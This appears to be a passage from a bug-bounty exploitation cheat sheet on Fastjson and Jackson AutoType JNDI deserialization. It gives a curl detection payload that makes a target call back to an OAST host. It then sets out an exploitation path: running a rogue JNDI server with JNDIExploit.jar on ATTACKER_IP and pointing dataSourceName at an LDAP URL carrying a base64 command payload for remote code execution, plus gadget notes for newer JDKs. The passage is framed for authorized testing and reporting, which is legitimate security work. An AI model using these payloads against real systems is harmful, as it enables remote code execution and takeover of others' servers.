### Fastjson / Jackson AutoType (JNDI Deserialization)

**Fingerprint:** Java API that parses a JSON request body and reflects/echoes it; sending an extra `@type` key changes behavior or errors with `autoType is not support`.

```bash
# Detection — DNS probe via JdbcRowSetImpl (works <= 1.2.80 patterns; SafeMode off)
curl -s "https://target.com/api/x" -H "Content-Type: application/json" -d '{
  "@type":"com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName":"ldap://OAST_ID.oast.site/a",
  "autoCommit":true
}'
# OAST DNS hit = AutoType reachable. Jackson equivalent abuses polymorphic @class / enableDefaultTyping.
```

**Exploit (Critical, RCE):** stand up a malicious JNDI server, then point `dataSourceName` at it.
```bash
# JNDI-Exploit-Kit / rogue-jndi serves an LDAP/RMI ref that returns an RCE gadget
java -jar JNDIExploit.jar -i ATTACKER_IP
# dataSourceName -> ldap://ATTACKER_IP:1389/Basic/Command/base64/<payload>
```
> **Note:** post-JDK-8u191, attacker JNDI must use a local-classpath gadget (BeanFactory/ELProcessor) instead of remote codebase. **Submittable:** OAST hit + landed gadget (reflected command output / shell). **N/A:** `autoType is not support` returned = blocked, move on.

---

